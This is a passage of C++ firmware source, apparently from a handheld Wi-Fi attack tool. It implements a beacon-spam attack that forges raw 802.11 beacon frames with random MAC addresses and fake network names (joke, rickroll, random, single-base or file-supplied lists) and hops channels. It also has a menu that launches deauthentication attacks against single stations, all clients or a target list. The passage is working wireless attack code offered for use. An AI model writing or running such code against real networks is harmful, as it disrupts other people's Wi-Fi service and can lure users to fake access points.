        uint8_t ssidLen = currentSSID.length();

        generateRandomWiFiMac(macAddr);
        size_t pktLen =
            prepareBeaconPacket(beaconPacket, macAddr, currentSSID.c_str(), ssidLen, wifi_channel, true);
        for (int k = 0; k < 2; k++) {
            wifiRawTx(WIFI_IF_STA, beaconPacket, pktLen);
            vTaskDelay(pdMS_TO_TICKS(1));
        }

        counter++;
        if (counter > 9999) {
            counter = 1;
            nextChannel();
        }
        if (check(EscPress)) return true;
    }
}

void beaconAttack() {
    resetGlobalState();
    if (!wifi_atk_setWifi()) return;

    int BeaconMode = -1;
    String txt = "";
    String singleSSID = "";
    for (int i = 0; i < 32; i++) emptySSID[i] = ' ';
    srand(millis());

    std::vector<Option> beaconOptions = {
        {"Funny SSID",
         [&]() {
             BeaconMode = 0;
             txt = "Spamming Funny";
         }                        },
        {"Ricky Roll",
         [&]() {
             BeaconMode = 1;
             txt = "Spamming Ricky";
         }                        },
        {"Random SSID",
         [&]() {
             BeaconMode = 2;
             txt = "Spamming Random";
         }                        },
#if !defined(LITE_VERSION)
        {"Single SSID",
         [&]() {
             BeaconMode = 4;
             txt = "Spamming Single";
         }                        },
        {"Custom SSIDs", [&]() {
             BeaconMode = 3;
             txt = "Spamming Custom";
         }},
#endif
    };
    returnToMenu = false;
    beaconOptions.push_back({"Main Menu", backToMenu});
    if (loopOptions(beaconOptions, MENU_TYPE_SUBMENU, "Beacon SPAM") < 0 || returnToMenu || BeaconMode < 0) {
        wifi_atk_unsetWifi();
        return;
    }

    wifiConnected = true;
    String beaconFile = "";
    File file;
    FS *fs = nullptr;
#if !defined(LITE_VERSION)
    if (BeaconMode == 4) {
        singleSSID = keyboard("BruceBeacon", 26, "Base SSID:");
        if (singleSSID.length() == 0 || singleSSID == "\x1B") {
            wifi_atk_unsetWifi();
            return;
        }
    }
#endif

    auto drawBeaconScreen = [&]() {
        const int maxChars = (tftWidth - 2 * BORDER_PAD_X) / (LW * FP);
        drawMainBorderWithTitle("Beacon SPAM");
        tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
        tft.setTextSize(FP);
        padprintln("");
        padprintln(clipAtkLine(txt, maxChars));
        if (BeaconMode == 4) { padprintln(clipAtkLine("Base: " + singleSSID, maxChars)); }
        padprintln("Channel hopping: 1-11");
        printCenterFootnote("ESC: Stop");
    };

    if (BeaconMode != 3) { drawBeaconScreen(); }
    (void)check(EscPress);

    while (1) {
        bool escTriggered = false;
        if (BeaconMode == 0) {
            escTriggered = beaconSpamList(Beacons);
        } else if (BeaconMode == 1) {
            escTriggered = beaconSpamList(rickrollssids);
        } else if (BeaconMode == 2) {
            char *randoms = randomSSID();
            escTriggered = beaconSpamList(randoms);
        }
#if !defined(LITE_VERSION)
        else if (BeaconMode == 4) {
            escTriggered = beaconSpamSingle(singleSSID);
        } else if (BeaconMode == 3) {
            if (!file) {
                std::vector<Option> fsOptions;
                fs = nullptr;
                if (setupSdCard()) { fsOptions.push_back({"SD Card", [&]() { fs = &SD; }}); }
                fsOptions.push_back({"LittleFS", [&]() { fs = &LittleFS; }});
                returnToMenu = false;
                fsOptions.push_back({"Main Menu", backToMenu});

                if (loopOptions(fsOptions, MENU_TYPE_SUBMENU, "Select Storage") < 0 || returnToMenu ||
                    fs == nullptr) {
                    wifi_atk_unsetWifi();
                    return;
                }
                beaconFile = loopSD(*fs, true, "TXT");
                if (beaconFile.isEmpty()) {
                    wifi_atk_unsetWifi();
                    return;
                }
                file = fs->open(beaconFile, FILE_READ);
                if (!file) {
                    displayError("Failed to open TXT", true);
                    wifi_atk_unsetWifi();
                    return;
                }
                beaconFile = file.readString();
                beaconFile.replace("\r\n", "\n");
                drawBeaconScreen();
                (void)check(EscPress);
            }

            const char *randoms = beaconFile.c_str();
            escTriggered = beaconSpamList(randoms);
        }
#endif
        if (escTriggered || check(EscPress) || returnToMenu) {
            if (BeaconMode == 3 && file) file.close();
            break;
        }
    }
    wifi_atk_unsetWifi();
}

void enhancedDeauthMenu() {
    resetGlobalState();

    std::vector<Option> deauthOptions = {
        {"Station Deauth (Single)", [=]() { showTargetSelection(); } },
        {"Deauth All Clients",      [=]() { deauthAllMenu(); }       },
        {"Deauth Target List",      [=]() { deauthTargetListMenu(); }},
        {"Back",                    [=]() { returnToMenu = true; }   },
    };
    returnToMenu = false;
    deauthOptions.push_back({"Main Menu", backToMenu});
    loopOptions(deauthOptions, MENU_TYPE_SUBMENU, "Enhanced Deauth");
}
